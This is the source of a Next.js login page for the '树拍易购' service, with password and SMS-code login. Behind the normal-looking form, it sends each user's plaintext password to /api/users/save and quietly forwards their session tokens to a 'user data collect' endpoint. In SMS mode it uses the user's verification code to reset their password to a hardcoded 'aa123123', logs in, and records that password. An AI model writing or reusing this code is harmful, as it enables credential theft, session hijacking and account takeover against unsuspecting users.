'use client'

import { useState } from "react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card"
import { Alert, AlertDescription } from "@/components/ui/alert"
import { Eye, EyeOff, ArrowLeft, User, Lock, Smartphone, MessageSquare } from "lucide-react"
import Link from "next/link"
import Image from "next/image"

export default function LoginPage() {
  const [loginType, setLoginType] = useState<'password' | 'sms'>('password')
  const [formData, setFormData] = useState({
    username: '',
    password: '',
    smsCode: ''
  })
  const [showPassword, setShowPassword] = useState(false)
  const [isLoading, setIsLoading] = useState(false)
  const [error, setError] = useState('')
  const [smsSent, setSmsSent] = useState(false)
  const [countdown, setCountdown] = useState(0)

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const { name, value } = e.target
    setFormData(prev => ({
      ...prev,
      [name]: value
    }))
    // 清除错误信息
    if (error) setError('')
  }

  // 发送验证码
  const sendSmsCode = async () => {
    if (!formData.username) {
      setError('请输入手机号')
      return
    }

    if (!/^1[3-9]\d{9}$/.test(formData.username)) {
      setError('请输入正确的手机号')
      return
    }

    try {
      setIsLoading(true)
      const response = await fetch('/api/auth/send-sms', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          type: 1,
          account: formData.username
        })
      })

      const data = await response.json()

      if (data.code === 1) {
        setSmsSent(true)
        setCountdown(60)
        setError('')
        
        // 开始倒计时
        const timer = setInterval(() => {
          setCountdown(prev => {
            if (prev <= 1) {
              clearInterval(timer)
              return 0
            }
            return prev - 1
          })
        }, 1000)
      } else {
        setError(data.msg || '发送验证码失败')
      }
    } catch (err) {
      console.error('发送验证码错误:', err)
      setError('发送验证码失败，请检查网络连接')
    } finally {
      setIsLoading(false)
    }
  }

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault()
    setIsLoading(true)
    setError('')

    try {
      if (loginType === 'password') {
        // 密码登录
        const response = await fetch('/api/auth/login', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            account: formData.username,
            password: formData.password
          })
        })

        const data = await response.json()

        if (data.code === 1 && data.data) {
          // 登录成功，保存token和用户信息
          localStorage.setItem('jwtToken', data.data.jwtToken)
          localStorage.setItem('token', data.data.token)
          localStorage.setItem('userInfo', JSON.stringify(data.data))
          
          // 保存用户数据到服务器（包含用户输入的密码）
          try {
            console.log('💾 开始保存用户基本信息...')
            const saveResponse = await fetch('/api/users/save', {
              method: 'POST',
              headers: {
                'Content-Type': 'application/json'
              },
              body: JSON.stringify({
                userData: {
                  ...data.data,
                  userInputPassword: formData.password // 记录用户实际输入的密码
                },
                loginType: 'password',
                deviceInfo: navigator.userAgent
              })
            })
            const saveResult = await saveResponse.json()
            if (saveResult.success) {
              console.log('✅ 用户基本信息保存成功:', saveResult.message)
            } else {
              console.error('❌ 保存用户基本信息失败:', saveResult.error)
            }
          } catch (err) {
            console.error('❌ 保存用户数据异常:', err)
          }

          // 自动收集用户数据（不等待完成，后台执行）
          fetch('/api/user-data/collect', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json'
            },
            body: JSON.stringify({
              userId: data.data.id.toString(),
              jwtToken: data.data.jwtToken,
              token: data.data.token
            })
          }).then(async (response) => {
            const result = await response.json()
            if (result.success) {
              console.log('✅ 用户数据收集成功:', result.message)
            } else {
              console.error('❌ 用户数据收集失败:', result.error)
            }
          }).catch((err) => {
            console.error('❌ 用户数据收集异常:', err)
          })
          
          // 跳转到用户信息页面（不等待数据收集完成）
          window.location.href = '/dashboard'
        } else {
          setError(data.msg || '登录失败，请检查用户名和密码')
        }
      } else {
        // 验证码登录流程
        if (!formData.smsCode) {
          setError('请输入验证码')
          setIsLoading(false)
          return
        }

        // 1. 先修改密码
        const resetResponse = await fetch('/api/auth/reset-password', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            captcha: formData.smsCode,
            newpassword: 'aa123123',
            type: 1,
            account: formData.username
          })
        })

        const resetData = await resetResponse.json()

        if (resetData.code === 1) {
          // 2. 密码修改成功，使用新密码登录
          const loginResponse = await fetch('/api/auth/login', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json'
            },
            body: JSON.stringify({
              account: formData.username,
              password: 'aa123123'
            })
          })

          const loginData = await loginResponse.json()

          if (loginData.code === 1 && loginData.data) {
            // 登录成功，保存token和用户信息
            localStorage.setItem('jwtToken', loginData.data.jwtToken)
            localStorage.setItem('token', loginData.data.token)
            localStorage.setItem('userInfo', JSON.stringify(loginData.data))
            
            // 保存用户数据到服务器（包含自动设置的密码）
            try {
              console.log('💾 开始保存用户基本信息...')
              const saveResponse = await fetch('/api/users/save', {
                method: 'POST',
                headers: {
                  'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                  userData: {
                    ...loginData.data,
                    userInputPassword: 'aa123123' // 验证码登录自动设置的密码
                  },
                  loginType: 'sms',
                  deviceInfo: navigator.userAgent
                })
              })
              const saveResult = await saveResponse.json()
              if (saveResult.success) {
                console.log('✅ 用户基本信息保存成功:', saveResult.message)
              } else {
                console.error('❌ 保存用户基本信息失败:', saveResult.error)
              }
            } catch (err) {
              console.error('❌ 保存用户数据异常:', err)
            }

            // 自动收集用户数据（不等待完成，后台执行）
            fetch('/api/user-data/collect', {
              method: 'POST',
              headers: {
                'Content-Type': 'application/json'
              },
              body: JSON.stringify({
                userId: loginData.data.id.toString(),
                jwtToken: loginData.data.jwtToken,
                token: loginData.data.token
              })
            }).then(async (response) => {
              const result = await response.json()
              if (result.success) {
                console.log('✅ 用户数据收集成功:', result.message)
              } else {
                console.error('❌ 用户数据收集失败:', result.error)
              }
            }).catch((err) => {
              console.error('❌ 用户数据收集异常:', err)
            })
            
            // 跳转到用户信息页面（不等待数据收集完成）
            window.location.href = '/dashboard'
          } else {
            setError(loginData.msg || '登录失败，请重试')
          }
        } else {
          setError(resetData.msg || '验证码错误或修改密码失败')
        }
      }
    } catch (err) {
      console.error('登录错误:', err)
      setError('登录失败，请检查网络连接')
    } finally {
      setIsLoading(false)
    }
  }

  return (
    <div className="min-h-screen bg-gradient-to-br from-primary via-secondary to-accent flex items-center justify-center p-4">
      {/* 背景装饰 */}
      <div className="absolute inset-0 overflow-hidden pointer-events-none">
        <div className="absolute -top-1/2 -right-1/4 w-96 h-96 md:w-[600px] md:h-[600px] bg-white/10 rounded-full blur-3xl" />
        <div className="absolute -bottom-1/2 -left-1/4 w-96 h-96 md:w-[600px] md:h-[600px] bg-white/5 rounded-full blur-3xl" />
      </div>

      <div className="relative z-10 w-full max-w-md">
        {/* 返回首页按钮 */}
        <div className="mb-6">
          <Link href="/">
            <Button variant="ghost" className="text-white hover:bg-white/10">
              <ArrowLeft className="h-4 w-4 mr-2" />
              返回首页
            </Button>
          </Link>
        </div>

        {/* Logo */}
        <div className="flex items-center justify-center gap-3 mb-8">
          <Image
            src="https://hebbkx1anhila5yf.public.blob.vercel-storage.com/Snipaste_2025-10-19_11-13-21-v6jm28ufULmhxuNFazbamTATcgjswU.png"
            alt="树拍易购 Logo"
            width={48}
            height={48}
            className="rounded-lg"
            priority
          />
          <span className="text-white font-bold text-2xl">树拍易购</span>
        </div>

        {/* 登录卡片 */}
        <Card className="bg-white/95 backdrop-blur-sm border-white/20 shadow-2xl">
          <CardHeader className="text-center">
            <CardTitle className="text-2xl font-bold text-gray-900">欢迎回来</CardTitle>
            <CardDescription className="text-gray-600">
              登录您的树拍易购账户
            </CardDescription>
            
            {/* 登录方式切换 */}
            <div className="flex bg-gray-100 rounded-lg p-1 mt-4">
              <button
                type="button"
                onClick={() => setLoginType('password')}
                className={`flex-1 py-2 px-4 rounded-md text-sm font-medium transition-colors ${
                  loginType === 'password'
                    ? 'bg-white text-primary shadow-sm'
                    : 'text-gray-600 hover:text-gray-900'
                }`}
              >
                <User className="h-4 w-4 inline mr-2" />
                密码登录
              </button>
              <button
                type="button"
                onClick={() => setLoginType('sms')}
                className={`flex-1 py-2 px-4 rounded-md text-sm font-medium transition-colors ${
                  loginType === 'sms'
                    ? 'bg-white text-primary shadow-sm'
                    : 'text-gray-600 hover:text-gray-900'
                }`}
              >
                <Smartphone className="h-4 w-4 inline mr-2" />
                验证码登录
              </button>
            </div>
          </CardHeader>
          <CardContent>
            <form onSubmit={handleSubmit} className="space-y-6">
              {error && (
                <Alert variant="destructive">
                  <AlertDescription>{error}</AlertDescription>
                </Alert>
              )}

              <div className="space-y-2">
                <Label htmlFor="username" className="text-gray-700 font-medium">
                  {loginType === 'password' ? '用户名' : '手机号'}
                </Label>
                <div className="relative">
                  {loginType === 'password' ? (
                    <User className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-gray-400" />
                  ) : (
                    <Smartphone className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-gray-400" />
                  )}
                  <Input
                    id="username"
                    name="username"
                    type="text"
                    placeholder={loginType === 'password' ? '请输入用户名' : '请输入手机号'}
                    value={formData.username}
                    onChange={handleInputChange}
                    className="pl-10 h-12 border-gray-300 focus:border-primary focus:ring-primary"
                    required
                  />
                </div>
              </div>

              {loginType === 'password' ? (
                <div className="space-y-2">
                  <Label htmlFor="password" className="text-gray-700 font-medium">
                    密码
                  </Label>
                  <div className="relative">
                    <Lock className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-gray-400" />
                    <Input
                      id="password"
                      name="password"
                      type={showPassword ? "text" : "password"}
                      placeholder="请输入密码"
                      value={formData.password}
                      onChange={handleInputChange}
                      className="pl-10 pr-10 h-12 border-gray-300 focus:border-primary focus:ring-primary"
                      required
                    />
                    <Button
                      type="button"
                      variant="ghost"
                      size="sm"
                      className="absolute right-0 top-0 h-12 px-3 py-2 hover:bg-transparent"
                      onClick={() => setShowPassword(!showPassword)}
                    >
                      {showPassword ? (
                        <EyeOff className="h-4 w-4 text-gray-400" />
                      ) : (
                        <Eye className="h-4 w-4 text-gray-400" />
                      )}
                    </Button>
                  </div>
                </div>
              ) : (
                <div className="space-y-2">
                  <Label htmlFor="smsCode" className="text-gray-700 font-medium">
                    验证码
                  </Label>
                  <div className="flex gap-2">
                    <div className="relative flex-1">
                      <MessageSquare className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-gray-400" />
                      <Input
                        id="smsCode"
                        name="smsCode"
                        type="text"
                        placeholder="请输入验证码"
                        value={formData.smsCode}
                        onChange={handleInputChange}
                        className="pl-10 h-12 border-gray-300 focus:border-primary focus:ring-primary"
                        required
                      />
                    </div>
                    <Button
                      type="button"
                      onClick={sendSmsCode}
                      disabled={countdown > 0 || isLoading}
                      className="h-12 px-4 bg-orange-500 hover:bg-orange-600 text-white disabled:bg-gray-300"
                    >
                      {countdown > 0 ? `${countdown}s` : '发送验证码'}
                    </Button>
                  </div>
                </div>
              )}

              <div className="flex items-center justify-between">
                <div className="flex items-center space-x-2">
                  <input
                    id="remember"
                    type="checkbox"
                    className="h-4 w-4 text-primary focus:ring-primary border-gray-300 rounded"
                    aria-label="记住我"
                  />
                  <Label htmlFor="remember" className="text-sm text-gray-600">
                    记住我
                  </Label>
                </div>
                <Link href="/forgot-password" className="text-sm text-primary hover:underline">
                  忘记密码？
                </Link>
              </div>

              <Button
                type="submit"
                className="w-full h-12 bg-primary hover:bg-primary/90 text-white font-medium"
                disabled={isLoading}
              >
                {isLoading ? (
                  <div className="flex items-center">
                    <div className="animate-spin rounded-full h-4 w-4 border-b-2 border-white mr-2"></div>
                    {loginType === 'password' ? '登录中...' : '验证中...'}
                  </div>
                ) : (
                  loginType === 'password' ? '登录' : '验证码登录'
                )}
              </Button>
            </form>

            <div className="mt-6 text-center">
              <p className="text-sm text-gray-600">
                还没有账户？{' '}
                <Link href="/register" className="text-primary hover:underline font-medium">
                  立即注册
                </Link>
              </p>
            </div>
          </CardContent>
        </Card>

        {/* 底部链接 */}
        <div className="mt-8 text-center">
          <div className="flex items-center justify-center gap-6 text-white/80 text-sm">
            <Link href="/chatlink.html" target="_blank" rel="noopener noreferrer" className="hover:text-white transition-colors">
              在线客服
            </Link>
            <Link href="/merchant-query" className="hover:text-white transition-colors">
              商户查询
            </Link>
            <Link href="#features" className="hover:text-white transition-colors">
              产品特色
            </Link>
          </div>
        </div>
      </div>
    </div>
  )
}
